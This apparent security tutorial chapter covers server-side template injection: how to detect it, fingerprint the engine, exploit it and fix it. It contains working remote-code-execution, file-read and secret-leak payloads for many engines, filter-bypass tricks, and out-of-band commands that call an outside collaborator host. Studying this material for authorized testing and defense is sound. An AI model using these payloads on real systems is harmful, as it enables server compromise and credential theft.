# 10 — Server-Side Template Injection (SSTI)

> **Level:** Zero → Research · **Impact:** Data exposure → file read → remote code execution → host/cloud compromise · **CWE-94 / CWE-1336** · **OWASP A03:2021 (Injection)**

---

## TL;DR

**SSTI** occurs when user input is concatenated into a **server-side template** and evaluated as template syntax rather than passed as data. Instead of rendering `{{ user_input }}` safely, the app renders the *string* `{{ 7*7 }}` → `49`, and attacker-chosen template expressions execute on the server. Impact ranges from secrets/config exposure to full RCE, depending on the engine and sandbox. Minimal proof: a unique arithmetic result or engine-specific expression in your own profile/preview. Fix: never build templates from user input; use static templates with auto-escaping and pass user data as variables. If users must author templates, use a sandboxed engine with a strict context allowlist — and do not expose it to untrusted users.

---

## 1. First principles

### 1.1 Template rendering vs data

A template engine (Jinja2, Twig, Smarty, Freemarker, Velocity, Thymeleaf, Handlebars, Pug, EJS, ERB, etc.) has two layers:

1. **Template source** — trusted code with placeholders/expressions (`{{ user.name }}`, `{% if %}`).
2. **Context/data** — untrusted values passed into the template (`user`, `product`, `settings`).

SSTI happens when the boundary is crossed: untrusted input becomes part of the **template source**.

```python
# SAFE: user input is data
template = env.from_string("Hello {{ name }}")
template.render(name=request.args["name"])       # name="{{7*7}}" renders literally as "{{7*7}}"

# VULNERABLE: user input is source
template = env.from_string("Hello " + request.args["name"])
template.render()                                 # name="{{7*7}}" renders as "49"
```

### 1.2 Why template syntax is dangerous

Template engines are small languages. Many expose object traversal, method calls, file/system helpers, or—even in "logic-less" engines—unsafe hooks when the template author is untrusted. A user who controls template syntax can often reach:

- **Context variables** (secrets, config, objects not meant for the page),
- **Engine internals** (classes, modules, globals, filters, helpers),
- **OS/file functions** (`os.popen`, `subprocess`, `Runtime.exec`, `system`), depending on engine/language/sandbox.

### 1.3 Why it happens

- Email/notification templates with user-supplied content (name/template preview, "merge tags").
- PDF/report/invoice generators allowing custom templates or HTML with template syntax.
- Page builders, CMS themes, admin-editable layouts, notification templates, and "magic" personalization.
- Error pages: `render_template_string("No results for " + query)`.
- Insecure use of `Template(...).render(...)` or `Flask.render_template_string`, `Twig\Environment::createTemplate`, `freemarker.template.Template`, `Velocity.evaluate`, `Handlebars.compile`, `ejs.render`, `ERB.new(...).result`.
- Client-side template injection (angular/Vue/Handlebars in browser) is a different, related bug (CSP/XSS); this page focuses on server-side.

---

## 2. Where it lives

| Surface | Example input | Likely engine |
|---|---|---|
| Email/notification templates | subject/body/name in preview | Jinja2, Twig, Freemarker, Handlebars, ERB |
| Invoice/report/PDF generators | custom header/footer, template selector | Jinja2, Twig, Thymeleaf, Freemarker |
| CMS/page builders | template/theme content | Twig, Smarty, Blade (limited), Velocity |
| Admin "mass email"/"template preview" | template body | Jinja2, Twig, Freemarker |
| URL/path/query reflected in error pages | `?q={{7*7}}`, 404 pages | Any |
| Search highlighting/snippets | snippet templates | Jinja2, Handlebars |
| User profile "format"/"greeting" | display name format | Various |
| Form builders / survey tools | custom labels with expressions | Various |
| Serverless/edge renderers | HTML templates in apps | EJS, Pug, Handlebars, Nunjucks |
| API response templating (gateways) | header/body transformations | Velocity, Freemarker, WireMock/API gateway engines |

**Fingerprinting clues:** error pages revealing engine names, template syntax in HTML/comments, static assets (`/static/...`), cookies/headers, framework defaults (`X-Powered-By`, `Server`), error text like `jinja2.exceptions`, `Twig\Error\SyntaxError`, `FreeMarker template error`, `org.thymeleaf.exceptions`, `VelocityException`, `Handlebars`, `EJS`.

---

## 3. Detection ladder

### Level 0 — Baseline and candidate inputs

- Find inputs whose value is reflected in a rendered page or email/report: names, search queries, messages, template previews.
- Send a harmless unique string with template-ish delimiters (see §3.1) and compare raw response with baseline.
- Avoid destructive expressions; use arithmetic (`7*7=49`, `7*'7'` variants) and unique markers.

### Level 1 — Engine-agnostic probes

Different engines use different delimiters. Send a **polyglot probe** and then targeted probes:

```text
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
{7*7}
{{7*'7'}}
{{7*7}}${7*7}<%= 7*7 %>
${{<%[%'"}}%\.
```

Look for `49` or computed output in the response, email, PDF, or preview. If the literal text is reflected unchanged, the input is likely data (or the engine uses different syntax). Note: some engines escape or strip syntax; test multiple contexts.

### Level 2 — Identify the engine

Use a decision tree of probes (verify results in a lab; versions and sandboxes differ):

| Probe | Result pattern | Candidate engine |
|---|---|---|
| `{{7*7}}` → `49` | Twig, Jinja2, Nunjucks, Pebble, Fluid |
| `{{7*'7'}}` → `7777777` | Jinja2 (Python string multiplication) |
| `{{7*'7'}}` → `49` | Twig (PHP numeric coercion) |
| `{{7*7}}` → error/literal | Not an engine that evaluates `{{ }}` arithmetic; try `${7*7}` (FreeMarker, JSP EL, Thymeleaf, SpEL) |
| `${7*7}` → `49` | Freemarker, JSP EL, Thymeleaf (with preprocessing), Spring EL |
| `#{7*7}` → `49` | JSF EL, some Spring/Thymeleaf contexts |
| `<%= 7*7 %>` → `49` | ERB (Ruby), EJS (Node), ASP-style engines |
| `{7*7}` or `{php}...` | Smarty (classic) |
| `[[${7*7}]]` / `*{7*7}` | Thymeleaf (preprocessing/inline) variants |

Use error messages for further identification: an invalid expression often reveals engine name/version (for example, FreeMarker vs Jinja2 stack traces).

The classic PortSwigger SSTI decision tree:

```text
${7*7}
  ├─ 49 → Freemarker / JSP EL / Thymeleaf-ish
  └─ literal
      {{7*7}}
        ├─ 49 → {{7*'7'}}
        │        ├─ 7777777 → Jinja2 (also check Nunjucks/Pebble variants)
        │        └─ 49 → Twig
        └─ literal → <%= 7*7 %> → ERB / EJS / JSP; {7*7} → Smarty
```

Also fingerprint by **errors**: invalid syntax often returns engine-specific stack traces or error messages. Use a unique probe string so you can search logs/errors.

### Level 3 — Context and sandbox probing

- Does the value go into a plain text context, HTML attribute, JS string, or inside an existing template expression?
- Is the engine sandboxed (Jinja2 SandboxedEnvironment, Twig sandbox extension, Freemarker `TemplateClassResolver` restrictions, Velocity secure uberspect)?
- Are dangerous objects/filters available? Start with harmless introspection:
  - Jinja2: `{{ config }}`, `{{ self }}`, `{{ lipsum.__globals__ }}` (lab only)
  - Twig: `{{ _self }}`, `{{ app.request.server.all|join(',') }}` (Symfony), custom filters/functions; on older/unsandboxed Twig also test callable-string tricks (see below)
- Try both **reflected** and **blind/stored** (email body, PDF) outputs.

### Level 4 — Blind SSTI

When the rendered output is not returned to you:

- Timing: `{{7*7}}` can't be timed directly, but engine-specific sleep payloads can (lab):
  - Freemarker (only if the configured `TemplateClassResolver` permits `Execute`): `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("sleep 5")}`
  - Jinja2: `{{ cycler.__init__.__globals__.os.popen('sleep 5').read() }}` (if available)
  - Twig: where unsandboxed and callable strings are still accepted (deprecated since Twig 3.15): `{{ ['sleep 5']|map('system')|join }}`
- Callbacks: command `curl http://$COLLAB/ssti-7f3a` or DNS `nslookup ssti-7f3a.$COLLAB`.
- Stored/PDF contexts: rendered output may appear in an emailed PDF or downloadable report; check the delivery channel.

---

## 4. Exploitation ladder

### 4.1 Minimal proof (safe)

1. Send `{{7*7}}` and `${7*7}` (plus other syntaxes from Section 3) in your own profile field/template preview.
2. Observe `49` in the rendered page/email/PDF.
3. Confirm with a second expression (`{{7*8}}` → `56`) to rule out coincidence.

That is sufficient to prove server-side template evaluation. Do not jump to RCE before confirming engine/context.

### 4.2 Jinja2 (Python/Flask)

```jinja2
{{7*7}}                                   → 49
{{7*'7'}}                                 → 7777777 (Python string multiplication)
{{config}}                               → app config (secrets, DB URIs, SECRET_KEY)
{{self}}                                  → template internals
{{namespace.__init__.__globals__.os.popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{''.__class__.mro()[1].__subclasses__()}}   → enumerate Python classes
```

- `config` and `self` are often enough to leak `SECRET_KEY`, DB creds, or environment config.
- Without direct `os` in globals, walk `__subclasses__()` (e.g., `subprocess.Popen` via class index) — indices vary by Python version/imports; use `{{''.__class__.mro()[1].__subclasses__()}}` to list.
- Filters can be abused: `{{ [].__class__.__base__.__subclasses__() }}`, `attr`, `map`, `select`, `format`.
- If a blacklist blocks `.` or `__`, use `attr` filter or `|attr('__class__')`, `request.args` to split strings, `{% set x = ... %}`.
- **Sandbox:** Jinja2 `SandboxedEnvironment` blocks many attributes; known escapes exist for specific versions, but do not assume — probe with harmless reads. Don't rely on "sandbox = safe" in reports.

### 4.3 Twig (PHP)

```twig
{{7*7}}                                  → 49
{{7*'7'}}                                → 49
{{ _self.env.registerUndefinedFilterCallback("exec") }}{{ _self.env.getFilter("id") }}   (legacy Twig 1.x; `_self.env` is not available on modern Twig)
{{ ['/etc/hostname']|map('file_get_contents')|join }}   (unsandboxed Twig still accepting string callables; deprecated since Twig 3.15)
{{ ['id']|map('system')|join }}          (same conditions: unsandboxed, string callable accepted)
{{ app.request.server.all|join(',') }}   (Symfony context; exposes server variables)
```

- Twig's `map`/`filter`/`sort` take arrow functions in modern Twig; passing a string callable such as `'system'` or `'file_get_contents'` still works in unsandboxed Twig 3.x but is deprecated since Twig 3.15, rejected in sandbox mode, and removed for these arguments in Twig 4.0. Test the exact version/configuration in a lab.
- `_self.env` access was a Twig 1.x vector and is not available on modern Twig. Modern Twig is usually safer by default, but custom filters/functions or exposed Symfony services can still create impact.
- With the sandbox enabled, only allow-listed filters/functions/tags and safe methods are callable; inspect custom extensions and allowed tags rather than relying on generic `system` payloads.

### 4.4 Freemarker (Java)

```freemarker
${7*7}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>${ob("java.lang.ProcessBuilder","id").start()}
<#assign jc="freemarker.template.utility.JythonRuntime"?new()>
<#assign value="freemarker.template.utility.Execute"?new()>${value("cat /etc/passwd")}
${"freemarker.template.utility.Execute"?new()("id")}
```

- `?new()` is controlled by the configured `TemplateClassResolver`: `UNRESTRICTED_RESOLVER` allows any class, `SAFER_RESOLVER` blocks `ObjectConstructor`, `Execute`, and `JythonRuntime`, and `ALLOWS_NOTHING_RESOLVER` blocks every `?new()` call. Check the configuration in a lab rather than assuming a default. Also check data-model objects (`product`, `user`) for exposed methods and `?api` availability (off by default; `api_builtin_enabled=true` enables it).

### 4.5 Velocity (Java)

```velocity
#set($x='')
$class.inspect("java.lang.Runtime").type.getRuntime().exec("id").waitFor()
#set($str=$class.inspect("java.lang.String").type)
#set($chr=$class.inspect("java.lang.Character").type)
#set($ex=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
$ex.waitFor()
#set($out=$ex.getInputStream())
#foreach($i in [1..$out.available()])$str.valueOf($chr.toChars($out.read()))#end
```

- Classic via `$class.inspect(...)` when `ClassTool`/`$class` is in context; modern Velocity/SecureUberspect blocks many.
- Alternative probes: `${class}`, `$context`, `$request`, `$session`.

### 4.6 Smarty (PHP)

```smarty
{7*7}
{php}echo `id`;{/php}                 (Smarty 2, {php} removed in Smarty 3 by default)
{math equation="x" x=...}
{system('id')}                        (only if registered as modifier/function)
{"id"|shell_exec}                     (if allowed modifiers)
{include file="file:///etc/passwd"}    (some configs)
```

- Smarty 3+ disables `{php}`; SSTI may be limited to file read/SSRF through allowed functions/tags. Check custom plugins/modifiers.

### 4.7 Thymeleaf / Spring EL (Java)

```text
${7*7}
*{7*7}
[[${7*7}]]
__${7*7}__::.x                       (preprocessing expression in Thymeleaf)
${T(java.lang.Runtime).getRuntime().exec('id')}
${T(java.lang.Runtime).getRuntime().exec('id').waitFor()}
${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).useDelimiter('\\A').next()}
```

- Thymeleaf **view names** (returned by controllers) can be vulnerable to "Thymeleaf view manipulation" / SSTI when user input becomes the view name and preprocessing (`__...__`) is enabled.
- Spring EL in Thymeleaf 3.0+ usually restricts `T()` for untrusted templates depending on configuration (`SpringELParser` restrictions); older/custom configs may allow.

### 4.8 ERB / EJS / Pug / Handlebars / Nunjucks (Node/Ruby)

```erb
<%= 7*7 %>
<%= system("id") %>
<%= `id` %>
<%= IO.popen("id").read %>
```

```ejs
<%= 7*7 %>
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

```pug
#{7*7}
- var x = global.process.mainModule.require('child_process')
= x.execSync('id')
```

```handlebars
{{7*7}}                    (Handlebars does not evaluate 7*7 as arithmetic; it outputs literal or empty)
{{#with "s" as |string|}} ... {{/with}}   (known RCE gadgets on old Handlebars with unsafe proto access)
```

```nunjucks
{{7*7}}
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
```

- Handlebars is logic-less; arithmetic `{{7*7}}` may not compute. Don't rule it out from that probe alone; check known prototype-access gadgets and helper availability.
- EJS/Pug/Nunjucks often have direct access to `process`/`global` unless `sandbox`/`escapeFunction` restrictions are configured.

### 4.9 Stored, blind, and second-order SSTI

- **Stored:** profile name/template saved, rendered later in admin views/emails. The exploit triggers when an admin or job renders it. Use harmless arithmetic first; for blind, use callbacks.
- **Email/PDF:** output isn't in HTTP response; check the email received (your own account) or generated PDF. If blind, use OOB payloads.
- **Logs:** template expressions in log messages processed by a log/template formatter are rare but possible.

---

## 5. Contexts and payloads (quick reference)

| Engine | Arithmetic proof | Config/context leak | RCE primitive (lab) |
|---|---|---|---|
| Jinja2 | `{{7*7}}` | `{{config}}`, `{{self}}` | `{{cycler.__init__.__globals__.os.popen('id').read()}}` |
| Twig | `{{7*7}}`, `{{7*'7'}}` | `{{_self}}`, `{{app.request.server.all}}` | `{{['id']|map('system')|join}}` (older/unsandboxed Twig accepting string callables) |
| Freemarker | `${7*7}` | `${.data_model}` | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` |
| Velocity | `#set($x=7*7)$x` | `$context` | `$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")` |
| Smarty | `{7*7}` | `{$smarty}` | old `{php}` / allowed modifiers |
| Thymeleaf | `${7*7}` / `[[${7*7}]]` | `${#ctx}`, `${session}` | `${T(java.lang.Runtime).getRuntime().exec('id')}` (if `T()` allowed) |
| ERB | `<%= 7*7 %>` | `<%= ENV.inspect %>` | `<%= system('id') %>` |
| EJS | `<%= 7*7 %>` | `<%= JSON.stringify(process.env) %>` | `<%= global.process.mainModule.require('child_process').execSync('id') %>` |
| Nunjucks | `{{7*7}}` | `{{range.constructor("return process.env")()}}` | `{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}` |

Full payload card: [payloads/ssti.md](../payloads/ssti.md).

---

## 6. Bypass matrix

| Defense | What it blocks | Bypass idea | Example |
|---|---|---|---|
| Blacklist `{{`, `}}`, `${`, `<%` | Simple probes | Alternate delimiters, encoding, engine-specific syntax, context break-out | Smarty `{7*7}`; Twig `{{['id']|map('system')|join}}` (older/unsandboxed) |
| Blacklist `_`, `__`, `.` | Attribute traversal | `attr` filter, `request.args`/variables, `|map`, bracket access, `__getitem__` alternatives | Jinja: `{{''|attr('__class__')}}`; `{{lipsum['__globals__']}}` |
| Blocks `class`, `mro`, `subclasses`, `os`, `system` | Naive WAF | Use other globals (`cycler`, `lipsum`, `joiner`, `namespace`), string concatenation, `attr`, `format`, dictionary access | `{{cycler.__init__.__globals__.os.popen('id').read()}}` (if `os` not blocked; else `['o'+'s']`) |
| Jinja sandbox | Unsafe attributes/calls | Sandbox escapes in specific versions; allowed filters/functions; context objects with dangerous methods | Test on lab matching version; don't assume |
| Twig sandbox | Arbitrary function calls | Allowed filters/functions/tags, `_self` access in old versions, Symfony services exposed in context | Check custom filters and `app` |
| Freemarker `TemplateClassResolver` | `?new()` for dangerous classes | Data-model object methods, permissive/custom resolvers, other allowed classes, `?api` if enabled | Inspect exposed objects and resolver config in a lab; `?api` requires `api_builtin_enabled=true` |
| Velocity secure uberspect | `$class` access | Context objects, `$request`, `$session`, macros, tools | Inspect `$context.keys` |
| Thymeleaf restrictions | `T()` / type access | Allowed utility objects, `#request`, model attributes, preprocessing expressions | `${#httpServletRequest}` etc. (version/config-dependent) |
| WAF keyword blocking | Known payloads | Encoding (URL, Unicode, HTML entities), splitting strings, JSON unicode escapes, whitespace alternatives | `{{7*7}}` variants; `|attr` indirection |
| Output not returned | In-band proof | Blind OOB, timing, PDF/email exfil, error messages | `sleep 5`/`curl $COLLAB` via engine primitives |
| Logic-less engine assumption | Arithmetic probes | Engine-specific helpers/partials/proto gadgets; client-side vs server-side confusion | Handlebars known gadgets (old versions) |

**Important:** `{{7*7}}` not computing does **not** prove safety. Many engines (Handlebars, logic-less, sandboxed) don't evaluate arithmetic but may still allow other primitives. Fingerprint the engine and test its specific feature surface.

---

## 7. Blind, stored, and edge cases

- **Blind SSTI** often appears in: contact-form confirmation emails, invoice PDFs, admin notification templates, support ticket auto-replies, webhook payload templates. Use unique markers and callbacks.
- **Stored SSTI** can be triggered by an admin viewing a profile or report; always use non-destructive arithmetic/callback first.
- **Nested contexts:** input inside an HTML attribute or JavaScript string in a template may need to break out of that context (`"}}...`) before template syntax is parsed, depending on engine timing.
- **Double rendering:** some apps render a template, then render the result again (e.g., email templating + CMS). Inputs may be sanitized on pass one and evaluated on pass two.
- **Server-side vs client-side template injection:** Angular/Vue expressions in the browser are XSS/CSTI, not server RCE. Don't mislabel; see [03](03-xss.md).
- **Sandbox nuance:** Jinja/Twig sandboxes are defense-in-depth, not guarantees; research sandbox escapes exist for specific versions. In reports, state the exact engine/version and observed primitive.
- **WAF/template filters:** some WAFs normalize/remove `{{`/`%` but miss encoded forms or alternate engine syntax; confirm whether WAF or app is interfering.

---

## 8. Chains

| Primitive | Next link | Final impact |
|---|---|---|
| SSTI arithmetic proof | Config/env leak (`{{config}}`, `ENV`) | Secrets, DB/cloud access |
| SSTI read | Read source/config → credentials | Pivot, ATO, cloud |
| SSTI RCE | Host/container command execution | Full server compromise, pivot |
| SSTI in email template | RCE when email is rendered by worker | Privileged RCE if worker has broader access |
| SSTI + PDF generator | File read/SSRF/RCE | Internal access, data exfil |
| SSTI in CMS theme | Admin-triggered code execution | Persistent compromise |
| SSTI config leak | Session secret → forge sessions | Auth bypass/ATO |

Related chains: [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md), [chains/05-upload-to-rce.md](../chains/05-upload-to-rce.md), [chains/08-auth-bypass-to-admin.md](../chains/08-auth-bypass-to-admin.md) (secret leak → forged session).

---

## 9. Real-world patterns

1. **Email/notification template previews** are a top SSTI source: product names, custom messages, and "personalized" templates are rendered server-side, often in background workers with broader access.
2. **PDF/invoice generators** combine SSTI with HTML rendering and SSRF. A template engine plus a headless browser can yield RCE via local file access or engine built-ins.
3. **Flask/Jinja2 `render_template_string`** on user input (search results, 404 pages, "hello" pages) is a classic bug in small apps and tutorials.
4. **Java enterprise stacks** (Freemarker/Velocity/Thymeleaf) appear in CMS, ticketing, and reporting software; older versions allow `?new()`/`$class` gadgets, while modern defaults restrict them. Version and configuration matter.
5. **Client-side template injection (CSTI)** in Angular/Vue apps is often triaged as XSS, but server-side SSTI in rendering services is RCE. Know which side executes your payload.
6. **Sandboxes can fail:** `SandboxedEnvironment` and Twig sandbox reduce impact but do not eliminate risk if untrusted users can author templates; custom filters/functions frequently reintroduce danger.
7. **Templating in low-code/workflow tools** (n8n, Node-RED, Retool-like builders, API gateways) is a growing attack surface; test expression fields and preview features.

---

## 10. Tooling

### 10.1 Manual workflow

```bash
# Arithmetic probe
curl -sk --data-urlencode 'name={{7*7}}' "https://$TARGET/profile/preview" | grep -F '49'

# Engine distinction
curl -sk --data-urlencode "name={{7*'7'}}" "https://$TARGET/profile/preview"

# Blind OOB (Jinja2-style, authorized lab only; adapt to confirmed engine)
curl -sk --data-urlencode "name={{cycler.__init__.__globals__.os.popen('curl http://$COLLAB/ssti').read()}}" \
  "https://$TARGET/profile/preview"
```

### 10.2 Tools

- **Burp Suite** — Repeater for probe matrix, Collaborator for blind SSTI.
- **tplmap** — automated SSTI detection/exploitation (use carefully, authorized only; verify engine and version).
- **SSTImap** — SSTI scanner/exploiter with engine-specific payloads.
- **interactsh** — OOB.
- **PayloadsAllTheThings — Server Side Template Injection**; engine docs; HackTricks SSTI.
- **Local labs:** PortSwigger SSTI labs (ERB, Freemarker, Velocity, Handlebars, Twig, Jinja2), HTB/TryHackMe rooms, custom Flask/Express/Twig apps matching the target stack version.

### 10.3 Engine testing discipline

- Test probes in the same context and version as the target (language, framework, engine version) using a local reproduction before escalating.
- Record which expression triggered, raw request, and rendered output.
- Prefer config/secret read over RCE if it proves the impact with less risk.

---

## 11. Remediation

### Primary

1. **Never construct templates from user input.** Treat user values as data passed to `render`/`render_template`/context variables (`render_template("hello.html", name=name)`), not concatenated into template source.
2. **Do not expose template authoring to untrusted users.** Admin-only template editing should still be treated as privileged code execution; restrict access, audit changes, and assume template authors can execute code unless sandboxed.
3. **Use static templates and allowlisted variables.** If users choose a template, map an ID to a server-side file; never accept a template name/body directly.
4. **Prefer logic-less templates or sandboxed engines** if untrusted template authoring is unavoidable. Use a maintained sandbox with a strict allowlist of variables, filters, functions, and methods (Jinja2 `SandboxedEnvironment` + custom policy; Twig `SandboxExtension` + `SecurityPolicy`; Freemarker `TemplateClassResolver.SAFER_RESOLVER`; Velocity secure uberspect).
5. **Escape by context** (HTML, attribute, JS, URL, CSS, email) with auto-escaping on, and disable dangerous features like Thymeleaf preprocessing (`__...__`) on untrusted data.

### Defense in depth

- Run template rendering in a low-privilege process/container with no inbound shell access, restricted filesystem, and least-privilege service account.
- Do not pass sensitive objects/config into template context; pass DTOs with only needed fields.
- Static analysis/lint rules to ban `render_template_string`, `Template(user_input)`, `createTemplate`, `evaluate`, `compile` with untrusted input.
- WAFs can catch known payloads but are not a fix; template syntax varies and bypasses are trivial.
- Tests: unit tests with `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` in every user-controlled field, asserting literal output.
- Monitor errors for template syntax traces and alert on suspicious expressions in preview/template fields.

---

## 12. Checklist

- [ ] Enumerated user inputs that may enter templates: profiles, search/error pages, emails/notifications, PDFs/reports, page builders, template previews, gateway transformations
- [ ] Baseline + polyglot probe + targeted engine probes (`{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, etc.)
- [ ] Engine identified (and version if possible) via probe behavior and error messages
- [ ] Confirmed server-side evaluation (not client-side CSTI) with a second arithmetic expression
- [ ] Tested stored/email/PDF/blind channels; OOB/timing proof with `$COLLAB`
- [ ] Probed context variables/config leaks before attempting RCE
- [ ] Tested sandbox/allowlist behavior and engine-specific primitives on matching lab versions
- [ ] Minimal proof only; no destructive commands, no persistence, no data dumping
- [ ] Cleanup: removed test templates/profile fields, callbacks, generated files
- [ ] Report includes engine/version, exact payload, raw response/evidence, impact, and engine-specific fix

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — Server-side template injection labs (ERB, Freemarker, Velocity, Jinja2, Twig, Handlebars).
- **SSTImap**, **tplmap** documentation; **PayloadsAllTheThings — Server Side Template Injection**.
- **Jinja2** sandbox docs; **Twig** `SandboxExtension`/`SecurityPolicy`; **Freemarker** `TemplateClassResolver` and `?new()` restrictions; **Velocity** secure uberspect; **Thymeleaf** security/expression restrictions.
- PortSwigger Research: "Server-side template injection" (James Kettle) — the canonical decision tree and exploitation primitives.
- OWASP WSTG-INPV, CWE-94/CWE-1336, OWASP Top 10 A03.
- **HTB / TryHackMe** web rooms with SSTI; local Flask/Express/Symfony/Spring labs matching target versions.

**Next:** [11 File upload](11-file-upload.md) · [Payload card: SSTI](../payloads/ssti.md) · [Bypass: WAF/filter bypass](../bypass/00-waf-filter-bypass.md) · [Chains: LFI → RCE](../chains/04-lfi-to-rce.md)
